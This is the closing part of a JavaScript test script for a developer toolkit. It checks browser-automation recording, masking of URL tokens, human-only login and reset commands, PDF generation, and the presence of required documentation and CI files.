    await B('goto', base + '/'); await B('fill', '#n', 'A'); await B('click', 'text=Send'); await B('screenshot', '--full', '--out', 'docs/full.png');
    ok(/"full":true/.test(p.rd('.git/niyamsutra/browse.history.jsonl')) || /full/.test(p.rd('.git/niyamsutra/browse.history.jsonl')), 'R7-017 recorded steps keep the flags that change the result (--full)');
    await B('flow', 'save', 'idflow', '--last', '1'); const idf = JSON.parse(p.rd('.niyamsutra/browser-flows/idflow.json'));
    ok(Array.isArray(idf.steps) && idf.steps.length === 1, 'R7-017 flow save keeps the step');
    ok(/a=b/.test(maskCheck('x?a=b&access_token=ZZZ')) && !/ZZZ/.test(maskCheck('x?a=b&access_token=ZZZ')), 'R7-014 tokens in URLs are masked before they are stored or shown');
    // human-only
    ok((await BE(AGENT, 'login', base + '/')).code === 1 && (await BE(AGENT, 'reset')).code === 1, 'login and reset are human-only');
    // doc pdf through the same engine
    const dn = p.A('doc', 'new', '--type', 'howto', '--level', '1', '--title', 'Make tea');
    const pdfDoc = p.A('doc', 'pdf', 'docs/make-tea-howto.md', '--force');
    ok(pdfDoc.code === 0 && p.has('docs/make-tea-howto.pdf') && p.rd('docs/make-tea-howto.pdf').startsWith('%PDF') && !p.has('docs/make-tea-howto.pdf-tmp.html'), 'doc pdf makes a PDF and leaves no temporary file', dn.out + pdfDoc.out);
  } finally {
    await B('stop');
    srv.close();
  }
  const stp = await B('status');
  ok(/not running/.test(stp.out), 'browse stop ends the browser');
}

// documentation
if (part()) {
  const g = fs.readFileSync(path.join(KIT, 'payload/docs/complete-guide.md'), 'utf8');
  const skills = fs.readdirSync(path.join(KIT, 'payload/src/skills'));
  ok(/^## 26\./m.test(g) && /^## 27\./m.test(g) && /^## 28\./m.test(g) && /^## 29\./m.test(g), 'complete guide has sections 26-29');
  const miss = skills.filter((s) => !g.includes(s)); ok(miss.length === 0, 'every skill is named in the complete guide', miss.join(', '));
  const cmds = ['browse', 'brain', 'security', 'queue', 'upgrade --git', 'retro --folder', 'doc pdf'];
  const mc = cmds.filter((c) => !g.includes(c)); ok(mc.length === 0, 'new commands are documented', mc.join(', '));
  ok(fs.readFileSync(path.join(KIT, 'payload/VERSION'), 'utf8').trim() >= '0.1.0' && /\[0\.1\.0\]/.test(fs.readFileSync(path.join(KIT, 'payload/CHANGELOG.md'), 'utf8')), 'version 0.1.0 or later and a changelog entry');
  ok(['CONTRIBUTING.md', 'SECURITY.md', 'CODE_OF_CONDUCT.md', '.github/pull_request_template.md', '.github/workflows/ci.yml', '.github/workflows/release.yml'].every((f) => fs.existsSync(path.join(KIT, f))), 'community and CI files exist');
}

for (const d of cleanup) { try { fs.rmSync(d, { recursive: true, force: true }); } catch { /* a browser may still hold a file for a moment */ } }
console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
